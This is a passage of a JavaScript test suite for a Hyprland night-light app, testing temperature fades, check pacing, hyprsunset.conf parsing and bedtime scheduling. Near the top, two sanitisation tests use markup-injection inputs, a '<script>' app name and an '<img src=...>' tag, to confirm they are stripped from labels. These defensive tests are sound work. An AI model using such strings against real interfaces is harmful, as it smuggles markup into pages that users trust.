  assert.deepStrictEqual(Model.withPausedApp(s, "<script>", true), ["gimp", "steam_app_*"])
  const full = settings({ pauseApps: Array.from({ length: Model.PAUSE_APPS_MAX }, (_, i) => "app" + i) })
  assert.strictEqual(Model.withPausedApp(full, "one-more", true).length, Model.PAUSE_APPS_MAX)
})

test("names from outside can't carry markup into a label", () => {
  const shown = Model.displayName('<img src="https://example.invalid/t">&amp;')
  assert.ok(!/[<>&]/.test(shown), shown)
  assert.strictEqual(Model.displayName("Fire\u0000fox\u001b"), "Firefox")
  assert.strictEqual(Model.displayName("x".repeat(80)).length, 60)
  assert.strictEqual(Model.displayName(null), "")
  assert.strictEqual(Model.displayName(undefined), "")
  assert.strictEqual(Model.displayName("  org.gnome.Nautilus "), "org.gnome.Nautilus")
})

// ---- Lighter checking -----------------------------------------------------------

// Steps through time the way Service.qml does: check, send a visible change,
// then sleep until the next thing is due, never longer than a minute.
function simulate(s, location, from, to, profileMinutes) {
  let now = from
  let last = null
  const checks = []
  const steps = []
  while (now < to) {
    checks.push(now)
    const level = Model.kelvinAt(s, location, now)
    // The service's own decision (Model.nextSend), not a copy of it.
    const kind = Model.nextSend(last, level, s, location, now)
    if (kind !== null) {
      steps.push({ at: now, from: last, to: level, kind })
      last = level
    }
    const due = Model.nextDueAt(s, location, now, profileMinutes || [])
    const wait = Math.min(due === null ? Model.CHECK_MS : due - now + 250, Model.CHECK_MS)
    now += Math.max(1000, wait)
  }
  return { checks, steps, last }
}

const miredGap = (a, b) => Math.abs(1000000 / a - 1000000 / b)

test("only a visible change is sent to hyprsunset", () => {
  assert.strictEqual(Model.isVisibleStep(null, 5000, 3000), true, "the first value always goes")
  assert.strictEqual(Model.isVisibleStep(5000, 5000, 3000), false)
  assert.strictEqual(Model.isVisibleStep(5000, 4990, 3000), false, "0.4 mired")
  assert.strictEqual(Model.isVisibleStep(5000, 4950, 3000), true, "2 mireds")
  assert.strictEqual(Model.isVisibleStep(3010, 3000, 3000), true, "the end of a fade always lands")
  assert.strictEqual(Model.isVisibleStep(6490, Model.OFF_TEMP, 3000), true, "so does off")
})

test("below 1000K only a new shader step is sent, never the same 1000K again (R7-FF1)", () => {
  assert.strictEqual(Model.sameOnScreen(800, 790), true, "the same 1000K, the same shader step")
  assert.strictEqual(Model.sameOnScreen(3000, 2990), false, "above 1000K every value differs")
  assert.strictEqual(Model.isVisibleStep(800, 790, 500), false)
  assert.strictEqual(Model.isVisibleStep(800, 700, 500), true, "a new shader step")
  assert.strictEqual(Model.isVisibleStep(510, 500, 500), true, "the end of a fade still lands")
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature: 500, fadeIn: 180, fadeOut: 180 })
  const run = simulate(s, place, at(2026, 11, 5, 20, 50), at(2026, 11, 6, 7, 10))
  const shown = (k) => Model.hyprsunsetKelvin(k) + "/" + Model.extraWarmStep(k)
  const ends = [500, Model.OFF_TEMP]
  for (const x of run.steps)
    if (x.from !== null && ends.indexOf(x.to) === -1) assert.notStrictEqual(shown(x.from), shown(x.to), "a send that changes nothing: " + x.from + " to " + x.to)
  // Every shader step still shows, in order, none skipped (the fade's end,
  // 500K itself, is sent too, still step 10).
  const warming = run.steps.filter((x) => x.from !== null && x.at <= at(2026, 11, 6, 0, 1)).map((x) => Model.extraWarmStep(x.to)).filter((step) => step > 0)
  assert.deepStrictEqual(warming.filter((step, i) => step !== warming[i - 1]), [1, 2, 3, 4, 5, 6, 7, 8, 9, 10], "the warm-up's shader steps")
  assert.ok(warming.length <= 11, warming.length + " deep-red sends in the warm-up")
  // Below 1000K, a send per shader step each way and the fade's end, not
  // one every 3 mireds (about 600 a night here before R7-FF1).
  const deep = run.steps.filter((x) => x.to < 1000).length
  assert.ok(deep <= 24, deep + " deep-red sends")
})

test("deep-red steps and a short fade's steps are sent straight, never faded over two seconds (R9-FF1)", () => {
  // Below 1000K only the shader moves: a new shader step is one send.
  const deep = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature: 800 })
  assert.strictEqual(Model.nextSend(900, 800, deep, place, at(2026, 11, 5, 23)), "step")
  // A five-minute warm-up to 500K moves about 30 mireds a step: still steps.
  const short = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature: 500, fadeIn: 5 })
  const run = simulate(short, place, at(2026, 11, 5, 20, 59), at(2026, 11, 5, 21, 7))
  const faded = run.steps.filter((x) => x.from !== null && x.kind === "fade")
  assert.deepStrictEqual(faded.map((x) => x.from + " to " + x.to), [], "steps faded over two seconds")
  // A real jump still fades: waking up in the middle of a fade.
  assert.strictEqual(Model.nextSend(Model.OFF_TEMP, 2000, short, place, at(2026, 11, 5, 21, 3)), "fade")
})

test("the service's send decision: a fade's last step always lands, a tiny middle step waits (Model.nextSend)", () => {
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature: 3000 })
  const night = at(2026, 11, 5, 23)
  assert.strictEqual(Model.nextSend(3005, 3000, s, place, night), "step", "half a mired, but it's where the fade ends")
  assert.strictEqual(Model.nextSend(3015, 3010, s, place, night), null, "half a mired in the middle: nothing visible")
  assert.strictEqual(Model.nextSend(3100, 3000, s, place, night), "step")
  assert.strictEqual(Model.nextSend(Model.OFF_TEMP, 3000, s, place, night), "fade", "a jump fades over two seconds")
  assert.strictEqual(Model.nextSend(null, 3000, s, place, night), "step", "the first value")
})

test("the end of the bedtime fade is a due moment (the service wakes for it)", () => {
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature: 3000, bedtime: true,
    bedtimeAt: "22:30", bedtimeTemperature: 2200 })
  const bed = Model.bedtimeAt(s, place, at(2026, 11, 5, 22, 40))
  assert.ok(bed && bed.lengthMs > 0, "bedtime fades")
  const end = bed.start + bed.lengthMs
  assert.strictEqual(Model.nextDueAt(s, place, end - 1000, []) <= end, true, "due by its end")
})

test("the documented look counts hold (README, Battery; CLAUDE.md rule 2)", () => {
  // A day's checks plus the look after each send, as the service paces them.
  const looks = (patch, where, day) => {
    const run = simulate(settings(patch), where, day, day + 86400000)
    return run.checks.length + run.steps.length
  }
  const oslo = { latitude: 59.91, longitude: 10.75, source: "custom", label: "" }
  for (const day of [at(2026, 6, 21, 12), at(2026, 12, 21, 12)]) {
    assert.ok(looks({ mode: "sun" }, place, day) < 1650, "defaults")
    for (const where of [place, oslo])
      assert.ok(looks({ mode: "sun", twilight: true, bedtime: true, dim: true }, where, day) < 1900, "twilight, bedtime and dimming")
    assert.ok(looks({ mode: "custom", fadeIn: 180, fadeOut: 180, temperature: 500 }, place, day) < 3000, "three-hour fades into deep red")
  }
})

test("the documented ranges and paces are what the code uses", () => {
  // Pinned as numbers: asserting them against the constants themselves
  // checked nothing (round 9).
  const n = (patch) => Model.normalizeSettings(patch)
  assert.deepStrictEqual([n({ temperature: 1 }).temperature, n({ temperature: 99999 }).temperature], [500, 5500])
  assert.deepStrictEqual([n({ fadeIn: 999 }).fadeIn, n({ fadeOut: -5 }).fadeOut], [180, 0])
  assert.deepStrictEqual([n({ sunsetOffset: -999 }).sunsetOffset, n({ sunsetOffset: 999 }).sunsetOffset], [-120, 180])
  assert.deepStrictEqual([n({ dimPercent: 1 }).dimPercent, n({ weekendDelay: 999 }).weekendDelay], [50, 180])
  assert.deepStrictEqual([Model.CHECK_MS, Model.MIN_STEP_MS, Model.MAX_HOLD_MINUTES], [60000, 5000, 720])
})

test("an identity profile reads as 6000K even if it names a temperature; the geocoder's first result is the one", () => {
  const p = Model.hyprsunsetProfiles("profile {\n  time = 07:00\n  identity = true\n  temperature = 4000\n}\n")
  assert.deepStrictEqual(p.values, [Model.FRESH_TEMP])
  const found = Model.geocodeResult(JSON.stringify({ results: [{ name: "Paris", country: "France", latitude: 48.85, longitude: 2.35 },
    { name: "Paris", country: "United States", latitude: 33.66, longitude: -95.56 }] }))
  assert.strictEqual(found.name, "Paris, France")
})

test("a big change fades over two seconds instead of snapping", () => {
  assert.strictEqual(Model.isBigJump(Model.OFF_TEMP, 3000), true)
  assert.strictEqual(Model.isBigJump(3100, 3000), false, "under four steps")
  assert.strictEqual(Model.isBigJump(null, 3000), false)
})

test("fade steps are spaced by what the eye can see", () => {
  const evening = (temperature, fadeIn) => settings({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature, fadeIn })
  const during = at(2026, 11, 5, 21, 2)
  // 6500K to 3000K is about 180 mireds: an hour makes ~60 steps, a minute apart.
  const step = Model.fadeStepMs(evening(3000, 60), place, during)
  assert.ok(Math.abs(step - 3600000 * Model.STEP_MIREDS / miredGap(Model.OFF_TEMP, 3000)) < 1, String(step))
  // A light tint has far fewer steps, so they're further apart.
  assert.ok(Model.fadeStepMs(evening(5500, 60), place, during) > 5 * step)
  // A short fade to deep red would step faster than every 5 seconds; it doesn't.
  assert.strictEqual(Model.fadeStepMs(evening(1000, 5), place, during), Model.MIN_STEP_MS)
  assert.strictEqual(Model.fadeStepMs(evening(3000, 60), place, at(2026, 11, 5, 23)), null, "outside a fade")
})

test("an hour's warm-up sends about one small step a minute and lands exactly", () => {
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature: 3000 })
  const run = simulate(s, place, at(2026, 11, 5, 20, 50), at(2026, 11, 5, 22, 30))
  const warmUp = run.steps.filter((x) => x.from !== null && x.at > at(2026, 11, 5, 21) && x.at <= at(2026, 11, 5, 22) + 2000)
  assert.ok(warmUp.length >= 50 && warmUp.length <= 70, warmUp.length + " steps")
  for (const x of warmUp) assert.ok(miredGap(x.from, x.to) <= 5, "a step the eye could catch: " + x.from + " to " + x.to)
  const end = warmUp[warmUp.length - 1]
  assert.strictEqual(end.to, 3000)
  assert.ok(end.at - at(2026, 11, 5, 22) < 2000, "lands as the warm-up ends")
  assert.ok(run.checks.length <= 110, run.checks.length + " checks; every 15 s would be 400")
})

test("a whole day takes about a check a minute instead of four", () => {
  const custom = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature: 3000 })
  const day = simulate(custom, place, at(2026, 11, 5, 12), at(2026, 11, 6, 12))
  assert.ok(day.checks.length < 1600, day.checks.length + " checks; every 15 s would be 5760")
  assert.ok(day.steps.length < 200, day.steps.length + " steps sent")
  assert.strictEqual(day.last, Model.OFF_TEMP)
  for (const x of day.steps) if (x.from !== null && x.to !== custom.temperature && x.to !== Model.OFF_TEMP) assert.ok(miredGap(x.from, x.to) <= 5, x.from + " to " + x.to)
  // Never longer than a minute between looks, so a change made elsewhere is seen.
  for (let i = 1; i < day.checks.length; i++) assert.ok(day.checks[i] - day.checks[i - 1] <= Model.CHECK_MS)
  const sun = settings({ mode: "sun", sunsetOffset: 30, temperature: 2500, fadeIn: 90, fadeOut: 45 })
  const sunDay = simulate(sun, place, at(2026, 11, 5, 12), at(2026, 11, 6, 12))
  assert.ok(sunDay.checks.length < 1600, sunDay.checks.length + " checks")
  for (const x of sunDay.steps) if (x.from !== null && x.to !== sun.temperature && x.to !== Model.OFF_TEMP) assert.ok(miredGap(x.from, x.to) <= 5)
})

test("the clear-down steps as evenly as the warm-up and ends on time", () => {
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature: 3000, fadeOut: 30 })
  const run = simulate(s, place, at(2026, 11, 6, 6, 20), at(2026, 11, 6, 7, 10))
  const down = run.steps.filter((x) => x.from !== null)
  assert.ok(down.length >= 50 && down.length <= 70, down.length + " steps")
  for (const x of down.slice(0, -1)) assert.ok(miredGap(x.from, x.to) <= 5, x.from + " to " + x.to)
  assert.strictEqual(down[down.length - 1].to, Model.OFF_TEMP)
  assert.ok(down[down.length - 1].at - at(2026, 11, 6, 7) < 2000)
  // No burst of checks at the start of the fade.
  const early = run.checks.filter((t) => t >= at(2026, 11, 6, 6, 30) && t < at(2026, 11, 6, 6, 31))
  assert.ok(early.length <= 3, early.length + " checks in the fade's first minute")
  // A check that lands on the fade's very first instant still sees the fade.
  const start = at(2026, 11, 6, 6, 30)
  assert.strictEqual(Model.nextDueAt(s, place, start, []), start + Model.fadeStepMs(s, place, start))
  assert.strictEqual(Model.kelvinAt(s, place, start), 3000)
  const ramp = Model.rampAt(s, place, at(2026, 11, 6, 6, 45))
  assert.strictEqual(ramp.warming, false)
  assert.ok(Math.abs(ramp.remainingMs - 15 * MIN) < 1)
  assert.ok(Math.abs(Model.rampAt(s, place, at(2026, 11, 5, 21, 15)).remainingMs - 45 * MIN) < 1, "and the warm-up's")
})

test("fades to deep red step finely too", () => {
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature: 1000 })
  const run = simulate(s, place, at(2026, 11, 5, 20, 50), at(2026, 11, 5, 22, 10))
  const fade = run.steps.filter((x) => x.from !== null && x.to !== 1000 && x.to !== Model.OFF_TEMP)
  assert.ok(fade.length > 100, fade.length + " steps")
  for (const x of fade) assert.ok(miredGap(x.from, x.to) <= 5, "a step the eye could catch: " + x.from + " to " + x.to)
  // Above 2500K it still rounds to 10K, so readings stay tidy.
  assert.strictEqual(Model.mixKelvin(Model.OFF_TEMP, 3000, 0.37) % 10, 0)
  assert.strictEqual(Model.mixKelvin(Model.OFF_TEMP, 1000, 0.9) % 10 === 0, false, "fine below 2500K")
})

test("the next check comes when something is due", () => {
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature: 3000 })
  assert.strictEqual(Model.nextDueAt(s, place, at(2026, 11, 5, 20), []), at(2026, 11, 5, 21), "the switch on")
  assert.strictEqual(Model.nextDueAt(s, place, at(2026, 11, 6, 6, 10), []), at(2026, 11, 6, 6, 30), "the clear-down starting")
  const held = settings(Object.assign({}, s, { override: { on: false, until: at(2026, 11, 5, 20, 15) } }))
  assert.strictEqual(Model.nextDueAt(held, place, at(2026, 11, 5, 20), []), at(2026, 11, 5, 20, 15), "a hold ending")
  const during = at(2026, 11, 5, 21, 10)
  assert.strictEqual(Model.nextDueAt(s, place, during, []), during + Model.fadeStepMs(s, place, during), "the next fade step")
  assert.strictEqual(Model.nextDueAt(settings({ mode: "always" }), place, during, []), null, "Always mode has nothing due")
  assert.strictEqual(Model.nextDueAt(settings({ mode: "sun" }), null, during, []), null, "nor does Sun mode with no location")
})

test("checks follow hyprsunset.conf's own switch times, and one just after", () => {
  const manual = settings({ mode: "always" })
  assert.strictEqual(Model.nextDueAt(manual, place, at(2026, 11, 6, 6, 59), [420]), at(2026, 11, 6, 7) + 2000)
  // hyprsunset can switch up to a minute late, so there's a second look.
  assert.strictEqual(Model.nextDueAt(manual, place, at(2026, 11, 6, 7) + 3000, [420]), at(2026, 11, 6, 7) + 62000)
  assert.strictEqual(Model.nextDueAt(manual, place, at(2026, 11, 6, 7, 5), [420]), at(2026, 11, 7, 7) + 2000)
  const run = simulate(manual, place, at(2026, 11, 6, 6, 55), at(2026, 11, 6, 7, 5), [420])
  assert.ok(run.checks.some((t) => t >= at(2026, 11, 6, 7) && t <= at(2026, 11, 6, 7) + 5000))
  assert.ok(run.checks.some((t) => t >= at(2026, 11, 6, 7, 1) && t <= at(2026, 11, 6, 7, 1) + 5000))
})

test("nothing due is ever in the past", () => {
  const all = [
    settings({ mode: "custom", onTime: "21:00", offTime: "07:00" }),
    settings({ mode: "custom", onTime: "09:00", offTime: "17:00", fadeIn: 0, fadeOut: 180 }),
    settings({ mode: "sun", sunsetOffset: 120, fadeIn: 180 }),
    settings({ mode: "sun", sunsetOffset: -60, ramp: false }),
    settings({ mode: "always" })
  ]
  for (const s of all) {
    for (let minute = 0; minute < 2880; minute += 13) {
      const now = at(2026, 11, 5, 0, minute) + 1234
      const due = Model.nextDueAt(s, place, now, [420])
      assert.ok(due !== null && due > now, s.mode + " at minute " + minute)
    }
  }
})

// ---- hyprsunset.conf ------------------------------------------------------------

const STOCK_HYPRSUNSET = [
  "# Makes hyprsunset do nothing to the screen by default",
  "# Without this, the default applies some tint to the monitor",
  "profile {",
  "    time = 07:00",
  "    identity = true",
  "}",
  "",
  "# To enable auto switch to nightlight, add to your .config/hypr/autostart.lua:",
  "# o.launch_on_start(\"hyprsunset\")",
  "# and use the following:",
  "# profile {",
  "#     time = 20:00",
  "#     temperature = 4000",
  "# }",
  ""
].join("\n")

test("Omarchy's hyprsunset.conf switches once, at 07:00, back to 6000K", () => {
  assert.deepStrictEqual(Model.hyprsunsetProfiles(STOCK_HYPRSUNSET), { minutes: [420], values: [Model.FRESH_TEMP] })
  const installed = "/usr/share/omarchy/config/hypr/hyprsunset.conf"
  if (fs.existsSync(installed))
    assert.deepStrictEqual(Model.hyprsunsetProfiles(fs.readFileSync(installed, "utf8")), { minutes: [420], values: [Model.FRESH_TEMP] })
})

test("profiles with a temperature read back as that temperature", () => {
  const text = "profile {\n  time = 7:30\n  identity = true\n}\nprofile {\n  time = 20:00 # evening\n  temperature = 4000\n  gamma = 0.8\n}\nprofile {\n  temperature = 3000\n}\n"
  assert.deepStrictEqual(Model.hyprsunsetProfiles(text), { minutes: [450, 1200], values: [Model.FRESH_TEMP, 4000] })
  // Comments are not settings: a commented-out time or temperature inside a profile is ignored.
  const commented = "profile {\n  time = 20:00\n  # time = 21:30\n  temperature = 4000 # temperature = 2500\n}\n"
  assert.deepStrictEqual(Model.hyprsunsetProfiles(commented), { minutes: [1200], values: [4000] })
  assert.deepStrictEqual(Model.hyprsunsetProfiles(""), { minutes: [], values: [] })
  assert.deepStrictEqual(Model.hyprsunsetProfiles(null), { minutes: [], values: [] })
  // Only the profile in effect counts as hyprsunset's own (R9-L3).
  const profiles = { minutes: [7 * 60, 20 * 60], values: [Model.FRESH_TEMP, 4000] }
  assert.strictEqual(Model.currentProfileValue(profiles, at(2026, 11, 5, 14)), Model.FRESH_TEMP, "the 07:00 one at 14:00")
  assert.strictEqual(Model.currentProfileValue(profiles, at(2026, 11, 5, 21)), 4000, "the 20:00 one at 21:00")
  assert.strictEqual(Model.currentProfileValue(profiles, at(2026, 11, 5, 5)), 4000, "before 07:00: yesterday's 20:00 one")
  assert.strictEqual(Model.currentProfileValue({ minutes: [], values: [] }, at(2026, 11, 5, 5)), null)
  // In the switch's own minute (Locus's look 2 s after it lands there).
  assert.strictEqual(Model.currentProfileValue(profiles, at(2026, 11, 5, 20, 0) + 30000), 4000, "20:00:30")
  assert.strictEqual(Model.currentProfileValue(profiles, at(2026, 11, 5, 19, 59) + 30000), Model.FRESH_TEMP, "19:59:30")
})

test("a switch time between two looks is hyprsunset's, not a hand", () => {
  const seven = at(2026, 11, 6, 7)
  assert.strictEqual(Model.profileSwitchBetween([420], seven - 30000, seven + 5000), true)
  assert.strictEqual(Model.profileSwitchBetween([420], seven + 30000, seven + 90000), true, "landed late, after the earlier look")
  assert.strictEqual(Model.profileSwitchBetween([420], seven + 120000, seven + 180000), false)
  assert.strictEqual(Model.profileSwitchBetween([0], at(2026, 11, 5, 23, 59, 30), at(2026, 11, 6, 0, 0) + 10000), true, "across midnight")
  assert.strictEqual(Model.profileSwitchBetween([420], 0, seven), false, "no earlier look")
  assert.strictEqual(Model.profileSwitchBetween([420], seven - 3 * 86400000, seven), true, "more than a day asleep: every switch has passed (R13-L8)")
  assert.strictEqual(Model.profileSwitchBetween([], seven - 3 * 86400000, seven), false, "...with no profiles, none")
  assert.strictEqual(Model.profileSwitchBetween([], seven - 30000, seven + 5000), false)
})

if (process.env.SUN_FIXTURE) {
  test("sun times match the reference list within a second", () => {
    const fixture = JSON.parse(fs.readFileSync(process.env.SUN_FIXTURE, "utf8"))
    for (const row of fixture) {
      const [y, mo, d] = row.date.split("-").map(Number)
      const times = Model.sunTimes(at(y, mo, d, 12), place.latitude, place.longitude)
      assert.ok(Math.abs(times.sunrise - row.sunrise) < 1000, "sunrise " + row.date)
      assert.ok(Math.abs(times.sunset - row.sunset) < 1000, "sunset " + row.date)
    }
    console.log("   compared " + fixture.length + " days")
  })
}

// ---- Bedtime ---------------------------------------------------------------------

// Thursday 5 November 2026 to Sunday the 8th; the 1st is the night the clocks go back.
const bedNight = (patch) => settings(Object.assign({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature: 3000,
  bedtime: true, bedtimeAt: "22:30", bedtimeTemperature: 2200, weekendDelay: 60, fadeIn: 60, fadeOut: 30 }, patch))
const steadySteps = (run, s) => run.steps.filter((x) => x.from !== null)
  .forEach((x) => assert.ok(miredGap(x.from, x.to) <= 5, "a step the eye could catch: " + x.from + " to " + x.to + " at " + new Date(x.at).toString()))

test("a bedtime up to 12 hours before the night starts covers the whole night; earlier is the day's", () => {
  // clockInNight: a time already past when the night starts, if within 12
  // hours, has been reached; one further back belongs to the day.
  const at = (hours) => new Date(2026, 2, 10, 23, 0).getTime() + hours * 3600000
  const level = (bedtimeAt) => Model.kelvinAt(Model.normalizeSettings({ mode: "custom", enabled: true, onTime: "22:00", offTime: "07:00",
    ramp: false, bedtime: true, bedtimeAt, bedtimeTemperature: 2000, temperature: 3000 }), null, at(0), false)
  assert.deepStrictEqual(["20:00", "15:00", "09:00", "23:30"].map(level), [2000, 2000, 3000, 3000])
})

test("bedtime is off by default and changes nothing until turned on", () => {
  const s = settings({ mode: "custom", onTime: "21:00", offTime: "07:00", temperature: 3000 })
  assert.strictEqual(s.bedtime, false)
  assert.strictEqual(s.bedtimeAt, "22:30")
  assert.strictEqual(s.bedtimeTemperature, 2200)
  assert.strictEqual(s.weekendDelay, 60)
  assert.strictEqual(Model.bedtimeAt(s, place, at(2026, 11, 5, 23)), null)
  assert.strictEqual(Model.kelvinAt(s, place, at(2026, 11, 6, 2)), 3000)
})

test("bedtime settings are checked and clamped field by field", () => {
  const s = settings({ bedtime: "yes", bedtimeAt: "25:00", bedtimeTemperature: 99999, weekendDelay: 1000 })
  assert.strictEqual(s.bedtime, false)
  assert.strictEqual(s.bedtimeAt, "22:30")
  assert.strictEqual(s.bedtimeTemperature, Model.MAX_TEMP)
  assert.strictEqual(s.weekendDelay, Model.MAX_WEEKEND_DELAY)
  const t = settings({ bedtime: true, bedtimeAt: "7:05", bedtimeTemperature: 100, weekendDelay: -30 })
  assert.deepStrictEqual([t.bedtime, t.bedtimeAt, t.bedtimeTemperature, t.weekendDelay], [true, "07:05", Model.MIN_TEMP, 0])
})

test("from bedtime the night warms to the bedtime level over the warm-up length", () => {
  const s = bedNight()
  assert.strictEqual(Model.kelvinAt(s, place, at(2026, 11, 5, 22)), 3000)
  assert.strictEqual(Model.nextDueAt(s, place, at(2026, 11, 5, 22), []), at(2026, 11, 5, 22, 30), "a check at bedtime")
  assert.strictEqual(Model.kelvinAt(s, place, at(2026, 11, 5, 22, 30)), 3000)
  const halfway = Model.kelvinAt(s, place, at(2026, 11, 5, 23))
  assert.ok(halfway < 3000 && halfway > 2200, String(halfway))
  assert.ok(Math.abs(miredGap(3000, halfway) - miredGap(halfway, 2200)) < 1, "even to the eye")
  assert.strictEqual(Model.kelvinAt(s, place, at(2026, 11, 5, 23, 30)), 2200)
  assert.strictEqual(Model.kelvinAt(s, place, at(2026, 11, 6, 3)), 2200)
  const clearing = Model.kelvinAt(s, place, at(2026, 11, 6, 6, 45))
  assert.ok(clearing > 2200 && clearing < Model.OFF_TEMP, "the morning clears from the bedtime level")
  assert.strictEqual(Model.kelvinAt(s, place, at(2026, 11, 6, 7)), Model.OFF_TEMP)
  assert.strictEqual(Model.restingKelvin(s, place, at(2026, 11, 5, 22)), 3000)
  assert.strictEqual(Model.restingKelvin(s, place, at(2026, 11, 5, 22, 45)), 2200, "a fade lands on where it's heading")
})

test("Friday and Saturday nights reach bedtime later", () => {
  const s = bedNight()
  assert.strictEqual(Model.bedtimeAt(s, place, at(2026, 11, 5, 23)).start, at(2026, 11, 5, 22, 30), "Thursday")
  assert.strictEqual(Model.bedtimeAt(s, place, at(2026, 11, 6, 23)).start, at(2026, 11, 6, 23, 30), "Friday")
  assert.strictEqual(Model.bedtimeAt(s, place, at(2026, 11, 8, 2)).start, at(2026, 11, 7, 23, 30), "Saturday, after midnight")
  assert.strictEqual(Model.bedtimeAt(s, place, at(2026, 11, 8, 23)).start, at(2026, 11, 8, 22, 30), "Sunday")
  assert.strictEqual(Model.kelvinAt(s, place, at(2026, 11, 6, 23)), 3000)
  const none = bedNight({ weekendDelay: 0 })
  assert.strictEqual(Model.bedtimeAt(none, place, at(2026, 11, 6, 23)).start, at(2026, 11, 6, 22, 30))
})

test("a bedtime after midnight belongs to the night before", () => {
  const s = bedNight({ bedtimeAt: "00:30" })
  assert.strictEqual(Model.bedtimeAt(s, place, at(2026, 11, 5, 21, 30)).start, at(2026, 11, 6, 0, 30))
  assert.strictEqual(Model.kelvinAt(s, place, at(2026, 11, 5, 23, 59)), 3000)
  assert.strictEqual(Model.kelvinAt(s, place, at(2026, 11, 6, 2)), 2200)
  // A night that starts after midnight still finds its bedtime.
  const late = bedNight({ onTime: "01:00", bedtimeAt: "02:00" })
  assert.strictEqual(Model.bedtimeAt(late, place, at(2026, 11, 6, 1, 30)).start, at(2026, 11, 6, 2))
})

test("a bedtime already past when the night starts covers the whole night", () => {
  const custom = bedNight({ onTime: "23:00" })
  assert.deepStrictEqual(Model.bedtimeAt(custom, place, at(2026, 11, 5, 23, 10)), { start: at(2026, 11, 5, 23), lengthMs: 0 })
  assert.strictEqual(Model.kelvinAt(custom, place, at(2026, 11, 6, 0, 30)), 2200)
  const warming = Model.kelvinAt(custom, place, at(2026, 11, 5, 23, 30))
  assert.ok(warming < Model.OFF_TEMP && warming > 2200, "the warm-up heads straight for the bedtime level")
  // Sun mode, with a bedtime an hour before sunset.
  const sunset = sunsetOn(5).sunset
  const early = new Date(sunset - 60 * MIN)
  const sun = bedNight({ mode: "sun", bedtimeAt: String(early.getHours()).padStart(2, "0") + ":" + String(early.getMinutes()).padStart(2, "0") })
  assert.strictEqual(Model.kelvinAt(sun, place, sunset + 61 * MIN), 2200)
  const run = simulate(sun, place, sunset - 10 * MIN, sunset + 70 * MIN)
  steadySteps(run, sun)
  assert.strictEqual(run.last, 2200)
})

test("a bedtime after the night ends is ignored", () => {
  const s = bedNight({ onTime: "18:00", offTime: "22:00" })
  assert.strictEqual(Model.bedtimeAt(s, place, at(2026, 11, 5, 21)), null)
  assert.strictEqual(Model.kelvinAt(s, place, at(2026, 11, 5, 21)), 3000)
})

test("bedtime needs a schedule and the night light on", () => {
  const night = at(2026, 11, 5, 23, 45)
  assert.strictEqual(Model.kelvinAt(bedNight({ mode: "always" }), place, night), 3000, "Always mode")
  assert.strictEqual(Model.kelvinAt(bedNight({ mode: "sun" }), null, night), 3000, "Sun mode with no location")
  assert.strictEqual(Model.kelvinAt(bedNight({ enabled: false }), place, night), Model.OFF_TEMP, "Locus off")
  const s = bedNight()
  const off = settings(Object.assign({}, s, Model.holdPatch(s, place, at(2026, 11, 5, 23), "off", 60)))
  assert.strictEqual(Model.kelvinAt(off, place, night), Model.OFF_TEMP)
  assert.strictEqual(Model.bedtimeAt(off, place, night), null)
  assert.strictEqual(Model.kelvinAt(s, place, night, true), Model.OFF_TEMP, "a paused app still wins")
})

test("holds at bedtime: warm keeps the bedtime level, Movie mode is milder, then bedtime again", () => {
  const s = bedNight()
  const warm = settings(Object.assign({}, s, Model.holdPatch(s, place, at(2026, 11, 5, 23, 40), "on", 60)))
  assert.strictEqual(Model.kelvinAt(warm, place, at(2026, 11, 5, 23, 45)), 2200)
  const film = settings(Object.assign({}, s, Model.holdPatch(s, place, at(2026, 11, 5, 22), "movie")))
  assert.strictEqual(Model.kelvinAt(film, place, at(2026, 11, 5, 23, 45)), 5000)
  assert.strictEqual(Model.restingKelvin(film, place, at(2026, 11, 5, 23, 45)), 5000)
  const after = settings(Object.assign({}, film, Model.holdEndPatch(film.override, film, place)))
  assert.strictEqual(Model.kelvinAt(after, place, at(2026, 11, 6, 0, 30)), 2200)
})

test("Gradual off reaches the bedtime level at once", () => {
  const s = bedNight({ ramp: false })
  assert.deepStrictEqual(Model.bedtimeAt(s, place, at(2026, 11, 5, 22)), { start: at(2026, 11, 5, 22, 30), lengthMs: 0 })
  assert.strictEqual(Model.kelvinAt(s, place, at(2026, 11, 5, 22, 29)), 3000)
  assert.strictEqual(Model.kelvinAt(s, place, at(2026, 11, 5, 22, 30)), 2200)
})

test("the temperature chosen after bedtime is the bedtime one", () => {
  const s = bedNight()
  assert.deepStrictEqual(Model.temperaturePatch(s, place, 2700, at(2026, 11, 5, 22)), { temperature: 2700 })
  assert.deepStrictEqual(Model.temperaturePatch(s, place, 1900, at(2026, 11, 5, 22, 40)), { bedtimeTemperature: 1900 })
  assert.strictEqual(Model.bedtimeReached(s, place, at(2026, 11, 5, 22, 29)), false)
  assert.strictEqual(Model.bedtimeReached(s, place, at(2026, 11, 5, 22, 30)), true)
  assert.strictEqual(Model.bedtimeReached(s, place, at(2026, 11, 6, 12)), false, "not in the day")
})

test("a night with bedtime steps evenly and still checks about once a minute", () => {
  const s = bedNight()
  const day = simulate(s, place, at(2026, 11, 5, 12), at(2026, 11, 6, 12))
  steadySteps(day, s)
  assert.ok(day.checks.length < 1600, day.checks.length + " checks")
  const bedFade = day.steps.filter((x) => x.at > at(2026, 11, 5, 22, 29) && x.at <= at(2026, 11, 5, 23, 31))
  assert.ok(bedFade.length >= 30 && bedFade.length <= 50, bedFade.length + " steps from 3000K to 2200K")
  assert.strictEqual(bedFade[bedFade.length - 1].to, 2200)
  assert.ok(bedFade[bedFade.length - 1].at - at(2026, 11, 5, 23, 30) < 2000, "lands as the fade ends")
  assert.strictEqual(day.last, Model.OFF_TEMP)
})

test("bedtime overlapping the warm-up or the clear-down still steps evenly", () => {
  const early = bedNight({ bedtimeAt: "21:30" })
  steadySteps(simulate(early, place, at(2026, 11, 5, 20, 50), at(2026, 11, 5, 23)), early)
  const short = bedNight({ onTime: "21:00", offTime: "23:00", fadeOut: 45 })
